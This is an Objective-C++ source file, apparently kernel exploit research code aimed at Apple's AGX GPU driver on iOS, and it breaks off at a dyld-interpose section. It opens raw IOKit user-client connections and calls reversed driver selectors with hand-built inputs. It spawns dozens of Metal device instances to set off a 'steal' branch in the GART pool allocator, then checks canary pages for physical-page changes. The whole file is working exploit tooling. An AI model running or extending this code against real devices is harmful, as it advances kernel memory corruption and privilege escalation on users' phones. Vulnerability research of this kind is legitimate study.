#include "steal_gart.h"
#include <vector>

#import <Foundation/Foundation.h>
#include <stdint.h>

extern "C" kern_return_t IOGPUCommandQueueSubmitCommandBuffers(void *q, uint64_t a1, const void *cbs, size_t cbSz, uint32_t *outStatus);
#import <IOKit/IOKitLib.h>
#include <dlfcn.h>
#include <mach/mach.h>
#include <errno.h>
#include <pthread.h>
#include <semaphore.h>
#include <stdatomic.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#define LOG_CAP 131072
static char g_logBuf[LOG_CAP];
static size_t g_logLen = 0;
static pthread_mutex_t g_logMu = PTHREAD_MUTEX_INITIALIZER;

static uint32_t g_victimConn = 0;
static uint32_t g_victimGartHint = 0;

static void sg_log(const char *fmt, ...) {
    char line[2048];
    va_list ap;
    va_start(ap, fmt);
    int n = vsnprintf(line, sizeof(line), fmt, ap);
    va_end(ap);
    if (n < 0) return;
    fprintf(stdout, "%s\n", line);
    fflush(stdout);
    pthread_mutex_lock(&g_logMu);
    size_t l = strlen(line);
    if (g_logLen + l + 2 < LOG_CAP) {
        memcpy(g_logBuf + g_logLen, line, l);
        g_logLen += l;
        g_logBuf[g_logLen++] = '\n';
        g_logBuf[g_logLen] = '\0';
    }
    pthread_mutex_unlock(&g_logMu);
}

// ---- Selector ABI constants verified against T8150 bootkc TableA (0x830cf18) ----
// clientType=1 (AGXDeviceUserClient table at 0x830cf18):
//   sel 2: stOut = 0x218 (GART info)
//   sel 6: s_new_command_queue (0xa07bfd4), stIn == [accel+0x270] (=0x410), stOut = 16B {qid, q+0x550}
//   sel 7: s_delete_command_queue (0xa07c2d8), sIn[0] = qid (u32)
//   sel 8: s_new_resource wrapper (0xa07c36c -> 0xa09b210), stIn >= 0x68 required by AGXResource::initialize!
//   sel 9: s_delete_resource (0xa07c4f4), sIn[0] = resource_id
//   sel 25: s_submit_command_buffers (0xa07c6fc), sIn=4, stIn variable, sOut=1
//   NEVER call sel 55 (deferred worker main loop sleeps on empty list).

#define SG_SEL_QUEUE_NEW   6
#define SG_SEL_QUEUE_DEL   7
#define SG_SEL_RES_NEW     8
#define SG_SEL_RES_DEL     9

static io_service_t find_agx_service(const char **matchedName) {
    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (svc) { if (matchedName) *matchedName = "AGXAcceleratorG18P"; return svc; }
    svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAccelerator"));
    if (svc) { if (matchedName) *matchedName = "AGXAccelerator"; return svc; }
    if (matchedName) *matchedName = "none";
    return 0;
}

// ---- Isolated selector call with timeout on helper thread ----
typedef struct {
    io_connect_t conn;
    uint32_t sel;
    uint64_t *sInHeap;
    uint32_t sInCnt;
    void *stInHeap;
    size_t stInSz;
    uint64_t sOut[8];
    uint32_t sOutCnt;
    uint8_t stOut[2048];
    size_t stOutSz;
    kern_return_t kr;
    dispatch_semaphore_t sem;
    atomic_int done;
} SgCallTask;

static void *sg_call_thread(void *arg) {
    SgCallTask *t = (SgCallTask *)arg;
    uint32_t sOutCnt = t->sOutCnt;
    size_t stOutSz = t->stOutSz;
    kern_return_t kr = IOConnectCallMethod(t->conn, t->sel,
                                          t->sInHeap, t->sInCnt,
                                          t->stInHeap, t->stInSz,
                                          sOutCnt ? t->sOut : NULL, &sOutCnt,
                                          t->stOut, &stOutSz);
    t->kr = kr;
    t->sOutCnt = sOutCnt;
    t->stOutSz = stOutSz;
    atomic_store(&t->done, 1);
    dispatch_semaphore_signal(t->sem);
    return NULL;
}

typedef struct {
    io_connect_t conn;
    uint32_t sel;
    const uint64_t *sIn;
    uint32_t sInCnt;
    const void *stIn;
    size_t stInSz;
    uint64_t sOut[8];
    uint32_t sOutCnt;
    uint8_t stOut[2048];
    size_t stOutSz;
    kern_return_t kr;
} SgCallCtx;

// Heap-backed isolation: on timeout the worker keeps its own heap buffers (never touches caller stack).
static int sg_call_timeout(SgCallCtx *c, uint32_t timeoutMs) {
    SgCallTask *t = (SgCallTask *)calloc(1, sizeof(SgCallTask));
    t->conn = c->conn;
    t->sel = c->sel;
    t->sInCnt = c->sInCnt;
    if (c->sIn && c->sInCnt > 0) {
        t->sInHeap = (uint64_t *)malloc(c->sInCnt * sizeof(uint64_t));
        memcpy(t->sInHeap, c->sIn, c->sInCnt * sizeof(uint64_t));
    }
    t->stInSz = c->stInSz;
    if (c->stIn && c->stInSz > 0) {
        t->stInHeap = malloc(c->stInSz);
        memcpy(t->stInHeap, c->stIn, c->stInSz);
    }
    t->sOutCnt = c->sOutCnt;
    t->stOutSz = c->stOutSz;
    t->kr = kIOReturnSuccess;
    atomic_store(&t->done, 0);
    t->sem = dispatch_semaphore_create(0);

    pthread_t th;
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setdetachstate(&attr, PTHREAD_CREATE_DETACHED);
    pthread_attr_setstacksize(&attr, 256 * 1024);
    int pr = pthread_create(&th, &attr, sg_call_thread, t);
    pthread_attr_destroy(&attr);
    if (pr != 0) {
        sg_log("  pthread_create failed=%d, calling inline", pr);
        sg_call_thread(t);
    } else {
        dispatch_semaphore_wait(t->sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)timeoutMs * 1000000LL));
    }

    if (atomic_load(&t->done)) {
        memcpy(c->sOut, t->sOut, sizeof(c->sOut));
        memcpy(c->stOut, t->stOut, sizeof(c->stOut));
        c->sOutCnt = t->sOutCnt;
        c->stOutSz = t->stOutSz;
        c->kr = t->kr;
        free(t->sInHeap);
        free(t->stInHeap);
        free(t);
        return 0;
    }
    // Timed out: intentionally leak task struct and buffers; detached thread owns them safely.
    c->kr = kIOReturnTimeout;
    return -1;
}

typedef struct {
    io_connect_t conn;
    io_service_t svc;
    uint32_t qid;
    int hasQueue;
    uint64_t gartBaseOut0;
    uint64_t resOutQwords[16];
    uint32_t resId;
    int hasRes;
} SgConn;

static int sg_open_one(io_service_t svc, uint32_t clientType, SgConn *out) {
    memset(out, 0, sizeof(*out));
    out->conn = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), clientType, &out->conn);
    if (kr != KERN_SUCCESS || out->conn == IO_OBJECT_NULL) {
        sg_log("  open clientType=%u failed kr=0x%x conn=%u", clientType, kr, out->conn);
        return -1;
    }
    // read-only sel 2 (stOut 0x218 = 536B in kernel table)
    SgCallCtx c;
    memset(&c, 0, sizeof(c));
    c.conn = out->conn;
    c.sel = 2;
    c.stOutSz = 0x218;
    int r = sg_call_timeout(&c, 2000);
    if (r != 0 || c.kr != 0) {
        sg_log("  conn=0x%x sel2 kr=0x%x timeout=%d", out->conn, c.kr, r != 0);
    } else {
        out->gartBaseOut0 = *(uint64_t *)&c.stOut[0];
        sg_log("  conn=0x%x sel2 ok out0=%#llx out[8..24]=%02x%02x%02x%02x", out->conn,
               (unsigned long long)out->gartBaseOut0, c.stOut[8], c.stOut[9], c.stOut[10], c.stOut[11]);
    }
    return 0;
}

// Build resource via sel 8 with stInSize >= 0x68 (fixes 0xe00002bc root cause).
static int sg_test_resource_type1(SgConn *sc) {
    uint8_t rIn[0x100];
    memset(rIn, 0, sizeof(rIn));
    *(uint32_t *)(rIn + 0x00) = 0;          // type = 0 (buffer)
    *(uint32_t *)(rIn + 0x04) = 0;          // field_04 = 0 (ror8 safe)
    *(uint64_t *)(rIn + 0x20) = 0;          // avoid high-addr special path
    *(uint64_t *)(rIn + 0x28) = 0;
    *(uint64_t *)(rIn + 0x48) = 0x10000;    // length = 64KB
    // +0x5c bit5 = 0

    SgCallCtx c;
    memset(&c, 0, sizeof(c));
    c.conn = sc->conn;
    c.sel = SG_SEL_RES_NEW;
    c.stIn = rIn;
    c.stInSz = 0x68;   // >= 0x68 required (passing 0x58 caused 0xe00002bc)
    c.stOutSz = 0x200; // generous output buffer

    sg_log("  [conn=0x%x] calling sel 8 (new_resource stIn=0x68 len=0x10000)...", sc->conn);
    int r = sg_call_timeout(&c, 3000);
    if (r != 0) {
        sg_log("  [conn=0x%x] sel 8 TIMEOUT (3s) -- thread parked, connection kept open", sc->conn);
        return -2;
    }
    sg_log("  [conn=0x%x] sel 8 returned kr=0x%x stOutSz=%zu", sc->conn, c.kr, c.stOutSz);
    for (int i = 0; i < 16; i++) {
        uint64_t q = *(uint64_t *)&c.stOut[i * 8];
        sc->resOutQwords[i] = q;
        if (i < 12) sg_log("    out[%d] (%#x) = 0x%016llx", i, i * 8, (unsigned long long)q);
    }
    if (c.kr != 0) return -1;

    // Parse candidate resource id: out+0x24 -> IOGPUResource res+0x30 per IOGPU.framework mapping
    // Try candidate IDs from out qwords (u32 fields) for delete or query? Be conservative:
    // Find a small non-zero u32 in first 0x40 bytes that looks like an ID, and verify by calling sel 26? No,
    // only delete what we created. Log candidates and test delete_resource on out+0x24 (per IOGPUResource layout).
    uint32_t rid_candidate = *(uint32_t *)&c.stOut[0x24];
    sc->resId = rid_candidate;
    sc->hasRes = 1;
    sg_log("    candidate resId(out+0x24)=%u, testing sel 9 delete_resource...", rid_candidate);
    return 0;
}

static void sg_test_delete_res_type1(SgConn *sc) {
    if (!sc->hasRes || !sc->resId) {
        // try other plausible offsets from outBuf if +0x24 is 0
        if (!sc->hasRes) return;
    }
    uint32_t cand = sc->resId;
    uint64_t sIn[1] = { cand };
    SgCallCtx c;
    memset(&c, 0, sizeof(c));
    c.conn = sc->conn;
    c.sel = SG_SEL_RES_DEL;
    c.sIn = sIn;
    c.sInCnt = 1;
    sg_log("  [conn=0x%x] calling sel 9 (del_resource sIn[0]=%u)...", sc->conn, cand);
    int r = sg_call_timeout(&c, 3000);
    if (r != 0) {
        sg_log("  [conn=0x%x] sel 9 TIMEOUT (3s)", sc->conn);
        return;
    }
    sg_log("  [conn=0x%x] sel 9 kr=0x%x", sc->conn, c.kr);
}

static int sg_test_queue_type1(SgConn *sc, uint32_t idx) {
    uint8_t qIn[0x410];
    memset(qIn, 0, sizeof(qIn));
    // Table A entry sel 6 requires stOutSize == 16 exactly (variable stIn). Passing 64 caused 0xe00002c2!
    SgCallCtx c;
    memset(&c, 0, sizeof(c));
    c.conn = sc->conn;
    c.sel = SG_SEL_QUEUE_NEW;
    c.stIn = qIn;
    c.stInSz = 0x410;
    c.stOutSz = 16;

    sg_log("  [conn#%u 0x%x] calling sel 6 (new_queue stIn=0x410 stOut=0x10, timeout=4000ms)...", idx, sc->conn);
    int r = sg_call_timeout(&c, 4000);
    if (r != 0) {
        sg_log("  [conn#%u 0x%x] sel 6 TIMED OUT after 4000ms! Leaving thread & conn untouched.", idx, sc->conn);
        return -2;
    }
    uint64_t qid64 = *(uint64_t *)&c.stOut[0];
    uint64_t qToken = *(uint64_t *)&c.stOut[8];
    sg_log("  [conn#%u 0x%x] sel 6 kr=0x%x stOutSz=%zu qid=%llu token=%#llx (NO HANG)",
           idx, sc->conn, c.kr, c.stOutSz, (unsigned long long)qid64, (unsigned long long)qToken);
    if (c.kr != 0) return -1;
    sc->qid = (uint32_t)qid64;
    sc->hasQueue = 1;
    return 0;
}

static void sg_delete_queue(SgConn *sc, uint32_t selDel) {
    if (!sc->hasQueue) return;
    uint64_t sIn[1] = { sc->qid };
    SgCallCtx c;
    memset(&c, 0, sizeof(c));
    c.conn = sc->conn;
    c.sel = selDel;
    c.sIn = sIn;
    c.sInCnt = 1;
    int r = sg_call_timeout(&c, 2000);
    sg_log("  [conn=0x%x] del queue sel=%u qid=%u -> %s kr=0x%x",
           sc->conn, selDel, sc->qid, r != 0 ? "TIMEOUT" : "ret", c.kr);
    sc->hasQueue = 0;
}

static void run_stage1_default(void) {
    const char *svcName = NULL;
    io_service_t svc = find_agx_service(&svcName);
    sg_log("=== STAGE1 BEGIN svc=%u name=%s ===", svc, svcName);
    if (!svc) return;

    SgConn type1Conns[6];
    memset(type1Conns, 0, sizeof(type1Conns));
    int nT1 = 0;

    // Part A: open 4 clientType=1 connections, check sel 2 window base per connection
    sg_log("-- Part A: open 4 clientType=1 connections & read sel 2 --");
    for (int i = 0; i < 4; i++) {
        if (sg_open_one(svc, 1, &type1Conns[i]) == 0) nT1++;
    }

    // Part B: sel 6 on connection #0 only first (isolated, timeout-protected)
    sg_log("-- Part B: sel 6 (stIn=0x410) isolated on conn#0 --");
    int q0 = -1;
    if (nT1 > 0) q0 = sg_test_queue_type1(&type1Conns[0], 0);

    // Part C: sel 8 (stIn=0x68) resource creation on conn#1 (independent of queue #0)
    sg_log("-- Part C: sel 8 (stIn=0x68, type=0, len=0x10000) on conn#1 --");
    if (nT1 > 1) {
        int rr = sg_test_resource_type1(&type1Conns[1]);
        if (rr == 0) sg_test_delete_res_type1(&type1Conns[1]);
    }

    // Part D1: if queue #0 built, try submitting one 64B dummy command buffer via sel 25
    if (type1Conns[0].hasQueue) {
        uint64_t sIn[4] = { type1Conns[0].qid, 0, 1, 0x40 };
        uint8_t cbIn[0x40]; memset(cbIn, 0, sizeof(cbIn));
        SgCallCtx sc25; memset(&sc25, 0, sizeof(sc25));
        sc25.conn = type1Conns[0].conn;
        sc25.sel = 25;
        sc25.sIn = sIn; sc25.sInCnt = 4;
        sc25.stIn = cbIn; sc25.stInSz = 0x40;
        sc25.sOutCnt = 1;
        sg_log("  [conn#0] calling sel 25 submit dummy CB (count=1 size=0x40)...");
        int r25 = sg_call_timeout(&sc25, 4000);
        sg_log("  sel 25 -> %s kr=0x%x sOutCnt=%u sOut0=%llu",
               r25 != 0 ? "TIMEOUT" : "ret", sc25.kr, sc25.sOutCnt, (unsigned long long)sc25.sOut[0]);
        usleep(300 * 1000);
    }

    // Part D: clean up queue #0 via sel 7
    if (type1Conns[0].hasQueue) sg_delete_queue(&type1Conns[0], SG_SEL_QUEUE_DEL);

    // Part E: open clientType=5 raw connections and test what sel 2 / sel 7 / sel 9 do on iPhone
    sg_log("-- Part E: clientType=5 raw connections --");
    SgConn t5[2];
    memset(t5, 0, sizeof(t5));
    for (int i = 0; i < 2; i++) sg_open_one(svc, 5, &t5[i]);
    if (t5[0].conn != IO_OBJECT_NULL) {
        // type=5 queue create via IOGPU.framework ABI: sel 7, stIn 0x410, stOut 16
        uint8_t qIn[0x410]; memset(qIn, 0, sizeof(qIn));
        SgCallCtx c; memset(&c, 0, sizeof(c));
        c.conn = t5[0].conn; c.sel = 7; c.stIn = qIn; c.stInSz = 0x410; c.stOutSz = 64;
        int r = sg_call_timeout(&c, 3000);
        sg_log("  type=5 sel7 stIn=0x410 -> %s kr=0x%x q0=%llu q1=%llu",
               r != 0 ? "TIMEOUT" : "ret", c.kr,
               (unsigned long long)*(uint64_t*)&c.stOut[0], (unsigned long long)*(uint64_t*)&c.stOut[8]);
        if (r == 0 && c.kr == 0) {
            // Try type=5 sel 8 or sel 9 for resource? Official type=5 sel 9 = resource create
            uint8_t rIn[0x100]; memset(rIn, 0, sizeof(rIn));
            *(uint64_t *)(rIn + 0x48) = 0x10000;
            SgCallCtx rc2; memset(&rc2, 0, sizeof(rc2));
            rc2.conn = t5[0].conn; rc2.sel = 9; rc2.stIn = rIn; rc2.stInSz = 0x68; rc2.stOutSz = 0x200;
            int rr = sg_call_timeout(&rc2, 3000);
            sg_log("  type=5 sel9 stIn=0x68 -> %s kr=0x%x stOutSz=%zu out0=%#llx out24=%u",
                   rr != 0 ? "TIMEOUT" : "ret", rc2.kr, rc2.stOutSz,
                   (unsigned long long)*(uint64_t*)&rc2.stOut[0], *(uint32_t*)&rc2.stOut[0x24]);
            // Keep t5[0] queue open or delete with type=5 sel 8? Do not guess delete; keep conn open until exit.
        }
    }

    // Summary of GART window hints from sel2
    for (int i = 0; i < nT1; i++) {
        sg_log("SUMMARY type1 conn#%d=0x%x sel2_out0=%#llx qid=%u hasRes=%d",
               i, type1Conns[i].conn, (unsigned long long)type1Conns[i].gartBaseOut0,
               type1Conns[i].qid, type1Conns[i].hasRes);
    }
    sg_log("=== STAGE1 DONE (holding conns 1s before return) ===");
    usleep(1000 * 1000);
}

#import <Metal/Metal.h>
#include "mtl_multi_gart.h"
#include "stale_tlb_oracle.h"

static NSString *g_s2ShaderSrc = @R"MSL(
#include <metal_stdlib>
using namespace metal;
kernel void s2_touch(device uint32_t* p [[buffer(0)]], constant uint32_t& v [[buffer(1)]], uint tid [[thread_position_in_grid]]) {
    if (tid == 0) p[0] = v;
}
)MSL";

// Load precompiled metallib from app bundle (avoids online compiler crashes on secondary MTLDevice instances).
static id<MTLLibrary> s2_load_lib(id<MTLDevice> dev) {
    NSString *path = [[NSBundle mainBundle] pathForResource:@"s2" ofType:@"metallib"];
    NSError *err = nil;
    id<MTLLibrary> lib = path ? [dev newLibraryWithURL:[NSURL fileURLWithPath:path] error:&err] : nil;
    if (!lib) {
        sg_log("  newLibraryWithURL(%s) failed for dev=%p err=%s, fallback to source", path.UTF8String, (__bridge void*)dev, err ? [[err description] UTF8String] : "none");
        lib = [dev newLibraryWithSource:g_s2ShaderSrc options:nil error:&err];
    }
    return lib;
}

// Submit a tiny compute CB on a specific instance's own queue and wait (timeout-protected).
static int s2_submit_cb(id<MTLDevice> dev, id<MTLCommandQueue> q, id<MTLComputePipelineState> pso, id<MTLBuffer> b, uint32_t val) {
    @autoreleasepool {
        id<MTLCommandBuffer> cb = [q commandBuffer];
        if (!cb) return -1;
        id<MTLComputeCommandEncoder> e = [cb computeCommandEncoder];
        if (!e) return -2;
        [e setComputePipelineState:pso];
        [e setBuffer:b offset:0 atIndex:0];
        [e setBytes:&val length:4 atIndex:1];
        [e useResource:b usage:MTLResourceUsageRead | MTLResourceUsageWrite];
        [e dispatchThreads:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
        [e endEncoding];
        dispatch_semaphore_t sem = dispatch_semaphore_create(0);
        [cb addCompletedHandler:^(id<MTLCommandBuffer> c) { (void)c; dispatch_semaphore_signal(sem); }];
        [cb commit];
        if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, 1500 * NSEC_PER_MSEC)) != 0) {
            return -3; // timeout
        }
        if (cb.status != MTLCommandBufferStatusCompleted) {
            return cb.error ? -(int)cb.error.code - 10000 : -(int)cb.status;
        }
        return 0;
    }
}

static void run_stage2_mtl_multi(uint32_t wantN, uint64_t param, const char *mode) {
    sg_log("=== STAGE 2A (MTL multi-instance pool steal) wantN=%u param=%llu mode=%s ===",
           wantN, (unsigned long long)param, mode ? mode : "");
    void **devPtrs = (void **)calloc(wantN + 8, sizeof(void *));
    uint32_t made = MTLMG_CreateDevices(wantN, devPtrs);
    sg_log("MTLMG_CreateDevices -> made=%u (of %u)", made, wantN);
    if (made < 4) {
        sg_log("Too few MTL instances (made=%u), aborting MTL-multi path cleanly.", made);
        return;
    }

    NSMutableArray *devs = [NSMutableArray array];
    NSMutableArray *qs = [NSMutableArray array];
    NSMutableArray *bufs = [NSMutableArray array];
    NSMutableArray *psos = [NSMutableArray array];
    std::vector<uint64_t> vas(made, 0);
    std::vector<uint32_t> warmBases(made, 0);
    std::vector<volatile uint32_t*> cpuPtrs(made, nullptr);
    std::vector<uint32_t> preOccWarm1(made, 0);
    uint32_t usedMade = 0;

    // Cache one library per process? Metal allows library per device; build PSO per instance from bundle metallib.
    for (uint32_t i = 0; i < made; i++) {
        @autoreleasepool {
            id<MTLDevice> d = devPtrs[i] ? (__bridge id<MTLDevice>)devPtrs[i] : nil;
            if (!d) break;
            id<MTLCommandQueue> q = (__bridge id<MTLCommandQueue>)MTLMG_DeviceQueue(i);
            if (!q) q = [d newCommandQueue];
            NSError *err = nil;
            id<MTLLibrary> lib = s2_load_lib(d);
            sg_log("  inst[%u] lib=%p err=%s", i, (__bridge void*)lib, err ? [[err description] UTF8String] : "none");
            if (!lib) break;
            id<MTLFunction> fn = [lib newFunctionWithName:@"s2_touch"];
            id<MTLComputePipelineState> pso = fn ? [d newComputePipelineStateWithFunction:fn error:&err] : nil;
            id<MTLBuffer> b = [d newBufferWithLength:0x10000 options:MTLResourceStorageModeShared];
            if (!b || !pso) {
                sg_log("  inst[%u] setup fail b=%p pso=%p err=%s", i, (__bridge void*)b, (__bridge void*)pso, err ? [[err description] UTF8String] : "none");
                break;
            }
            uint32_t wb = 0x5A000000u + i * 0x10000u;
            volatile uint32_t *cp = (volatile uint32_t *)b.contents;
            for (int pg = 0; pg < 4; pg++) cp[pg * 4096] = wb + pg;

            vas[i] = b.gpuAddress;
            warmBases[i] = wb;
            cpuPtrs[i] = cp;
            [devs addObject:d];
            [qs addObject:q];
            [bufs addObject:b];
            [psos addObject:pso];
            usedMade++;
            if (i < 4 || (i % 16) == 0) {
                uint32_t conn = MTLMG_DeviceConnect(i);
                sg_log("  inst[%u] dev=%p q=%p conn=0x%x bufVA=%#llx warm1=%#x", i, (__bridge void*)d, (__bridge void*)q, conn, (unsigned long long)vas[i], warmBases[i]+1);
            }
        }
    }
    static NSMutableArray *sKeepDevs, *sKeepQs, *sKeepBufs, *sKeepPsos;
    sKeepDevs = devs; sKeepQs = qs; sKeepBufs = bufs; sKeepPsos = psos;
    (void)sKeepDevs; (void)sKeepQs; (void)sKeepBufs; (void)sKeepPsos;
    sg_log("Prepared %u independent MTL instances (all retained, never released).", usedMade);

    // Sanity: submit 1 warm CB on inst[0] only first, log status.
    if (usedMade > 0) {
        int r0 = s2_submit_cb(devs[0], qs[0], psos[0], bufs[0], 0x99990000u);
        sg_log("Sanity warm CB on inst[0] -> r=%d", r0);
        // restore canary page 0 for inst[0]
        ((volatile uint32_t*)cpuPtrs[0])[0] = warmBases[0];
    }

    // Phase 1: first occupyN (<=63) instances each submit 1 CB on their OWN GART queue and wait.
    uint32_t occupyN = usedMade > 2 ? (usedMade - 2 > 63 ? 63 : usedMade - 2) : usedMade;
    uint32_t okOcc = 0;
    for (uint32_t i = 0; i < occupyN; i++) {
        // For inst[0], pages 1..3 untouched by p[0] write anyway
        int r = s2_submit_cb(devs[i], qs[i], psos[i], bufs[i], 0x11110000u + i);
        if (r == 0) okOcc++;
        else sg_log("  occupy CB inst[%u] failed r=%d", i, r);
        if ((i % 16) == 15) sg_log("  ...occupy progress %u/%u ok=%u", i+1, occupyN, okOcc);
    }
    sg_log("Phase1 occupy done: %u/%u CBs completed & waited (pool slots claimed, refcount->0).", okOcc, occupyN);

    // Phase 2: fresh instances (GART m_contextID == -1) submit CB -> trigger pool_alloc steal branch.
    uint32_t trigN = 0;
    for (uint32_t i = occupyN; i < usedMade && trigN < 4; i++, trigN++) {
        int r = s2_submit_cb(devs[i], qs[i], psos[i], bufs[i], 0x22220000u + i);
        sg_log("  trigger CB inst[%u] (fresh GART) -> r=%d", i, r);
    }
    usleep(200 * 1000);

    // Phase 3A: pure CPU-side check (zero GPU submission!) of all instances' canary pages 1..3 (GPU never wrote them).
    int cpuChanged = 0;
    for (uint32_t i = 0; i < usedMade; i++) {
        uint32_t expected = warmBases[i] + 1;
        uint32_t got = cpuPtrs[i][4096];
        if (got != expected) {
            sg_log("  [CPU-ANOMALY] inst[%u] page1 cpu val=%#x expected=%#x (physical page changed!)", i, got, expected);
            cpuChanged++;
        }
    }
    sg_log("Phase3A CPU canary check: %u anomalies across %u instances.", cpuChanged, usedMade);

    // Phase 3B: submit a read-only-style probe CB per instance on its own queue using a precompiled s2_touch variant?
    // We reuse s2_touch writing known value to page0 only, and check cb.status/error for context invalidation.
    // (Note: submitting on a stolen old_gart will re-trigger pool_alloc -> rebind slot, which we log.)
    int cbAnom = 0;
    for (uint32_t i = 0; i < usedMade; i++) {
        int r = s2_submit_cb(devs[i], qs[i], psos[i], bufs[i], 0x33330000u + i);
        if (r != 0) {
            cbAnom++;
            sg_log("  [CB-ANOMALY] inst[%u] post-steal CB r=%d (non-zero!)", i, r);
        }
    }
    sg_log("Phase3B post-steal CB status scan: %u anomalies (of %u).", cbAnom, usedMade);
    sg_log("=== STAGE 2A MTL-multi DONE (all instances retained alive) ===");
}

static int sg_call_raw(io_connect_t conn, uint32_t sel,
                       const uint64_t *sIn, uint32_t sInCnt,
                       const void *stIn, size_t stInSz,
                       uint64_t *sOut, uint32_t *sOutCnt,
                       uint8_t *stOut, size_t *stOutSz,
                       uint32_t timeoutMs) {
    SgCallCtx c;
    memset(&c, 0, sizeof(c));
    c.conn = conn;
    c.sel = sel;
    c.sIn = sIn; c.sInCnt = sInCnt;
    c.stIn = stIn; c.stInSz = stInSz;
    if (sOut && sOutCnt) { c.sOutCnt = *sOutCnt; }
    if (stOut && stOutSz) { c.stOutSz = *stOutSz; }
    int r = sg_call_timeout(&c, timeoutMs);
    if (r == 0) {
        if (sOut && sOutCnt) { memcpy(sOut, c.sOut, (*sOutCnt < 8 ? *sOutCnt : 8) * 8); *sOutCnt = c.sOutCnt; }
        if (stOut && stOutSz) { memcpy(stOut, c.stOut, (*stOutSz < 2048 ? *stOutSz : 2048)); *stOutSz = c.stOutSz; }
        return (int)c.kr;
    }
    return -999;
}

typedef struct {
    io_connect_t conn;
    uint32_t qid, nqId;
    uint32_t ridA, ridB, ridC;
    uint64_t vaA, vaB;
    volatile uint8_t *cpuB;
} RawNode;

static int raw_setup_node(io_service_t svc, RawNode *n, int withRes) {
    memset(n, 0, sizeof(*n));
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &n->conn);
    if (kr != 0 || !n->conn) { n->conn = 0; return -1; }
    uint8_t qIn[0x410]; memset(qIn, 0, sizeof(qIn));
    uint8_t qOut[16]; memset(qOut, 0, 16); size_t qOutSz = 16;
    int kr6 = sg_call_raw(n->conn, 6, NULL, 0, qIn, sizeof(qIn), NULL, NULL, qOut, &qOutSz, 2000);
    if (kr6 != 0) { sg_log("  conn=0x%x sel6 failed kr=0x%x", n->conn, kr6); return -2; }
    n->qid = (uint32_t)*(uint64_t *)&qOut[0];

    uint64_t nsIn[2] = { 0x100, 0x28 };
    uint8_t nOut[16]; memset(nOut, 0, 16); size_t nOutSz = 16;
    int kr14 = sg_call_raw(n->conn, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz, 2000);
    n->nqId = kr14 == 0 ? *(uint32_t *)&nOut[8] : 0;
    uint64_t bIn[2] = { n->qid, n->nqId };
    int kr24 = sg_call_raw(n->conn, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL, 2000);
    if (kr14 != 0 || kr24 != 0) sg_log("  conn=0x%x sel14 kr=0x%x sel24 kr=0x%x", n->conn, kr14, kr24);

    if (withRes) {
        for (int k = 0; k < 2; k++) {
            uint8_t rIn[0x68]; memset(rIn, 0, sizeof(rIn));
            *(uint64_t *)(rIn + 0x48) = 0x10000;
            uint8_t rOut[0x100]; memset(rOut, 0, sizeof(rOut)); size_t rOutSz = sizeof(rOut);
            int kr8 = sg_call_raw(n->conn, 8, NULL, 0, rIn, sizeof(rIn), NULL, NULL, rOut, &rOutSz, 2000);
            uint32_t rid = *(uint32_t *)&rOut[0x24];
            uint64_t va = *(uint64_t *)&rOut[0];
            uint64_t cpu = *(uint64_t *)&rOut[8];
            if (k == 0) { n->ridA = rid; n->vaA = va; }
            else {
                n->ridB = rid; n->vaB = va;
                // verify cpu pointer mapped before writing
                vm_address_t addr = (vm_address_t)cpu; vm_size_t rsz = 0x1000; natural_t depth = 0;
                struct vm_region_basic_info_64 info; mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
                kern_return_t vkr = vm_region_64(mach_task_self(), &addr, &rsz, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&info, &cnt, (mach_port_t*)&depth);
                if (kr8 == 0 && vkr == KERN_SUCCESS && cpu) n->cpuB = (volatile uint8_t *)(uintptr_t)cpu;
            }
        }
    }
    return 0;
}

static int raw_submit25(RawNode *n, int fillSeg, int *out0, uint32_t *elapsedMs) {
    uint64_t sIn[4] = { n->qid, 0, 1, 0x40 };
    uint8_t rec[0x40]; memset(rec, 0, sizeof(rec));
    if (fillSeg && n->cpuB && n->ridA && n->ridB) {
        // Build segment list in resource B shared memory:
        // [B+0x08] u32 = segmentCount (1)
        // [B+0x10] segment entry (0x20 bytes):
        //   +0x00 u64: reserved/cmd?
        //   +0x08 u32 startRange=0, +0x0c u32 endRange=0
        //   +0x10 u32 cmdBufOffset = 0
        //   +0x1c u32 resourceEntryCount = 0 (top 6 bits must be 0)
        for (int i = 0; i < 0x80; i++) n->cpuB[i] = 0;
        *(volatile uint32_t *)(n->cpuB + 0x08) = 1;
        *(volatile uint32_t *)(rec + 0x00) = n->ridA;
        *(volatile uint32_t *)(rec + 0x04) = n->ridB;
        *(volatile uint32_t *)(rec + 0x08) = n->ridA; // non-zero so boundary math uses valid objects
        // rec + 0x10 = 0 (skip extra notification lookup), rec + 0x18 = 0, rec + 0x20 = 0
    }
    uint64_t so[2] = {0}; uint32_t soc = 1;
    struct timespec t0, t1; clock_gettime(CLOCK_MONOTONIC, &t0);
    int kr = sg_call_raw(n->conn, 25, sIn, 4, rec, sizeof(rec), so, &soc, NULL, NULL, 3000);
    clock_gettime(CLOCK_MONOTONIC, &t1);
    uint32_t ms = (uint32_t)((t1.tv_sec - t0.tv_sec) * 1000 + (t1.tv_nsec - t0.tv_nsec) / 1000000);
    if (elapsedMs) *elapsedMs = ms;
    if (out0) *out0 = (int)(uint32_t)so[0];
    return kr;
}


// ===== Golden cbEntry capture via dyld interpose (Stage 2C) =====
static int g_capActive = 0;
static int g_capDone = 0;
static uint64_t g_capSIn[4];
static uint8_t g_capCb[0x80];
static size_t g_capCbSz = 0;
static int g_ioCapCount = 0;

typedef kern_return_t (*IOGPUSubmitFn)(void *q, uint64_t a1, const void *cbs, size_t cbSz, uint32_t *outStatus);
static IOGPUSubmitFn g_origSubmit = NULL;

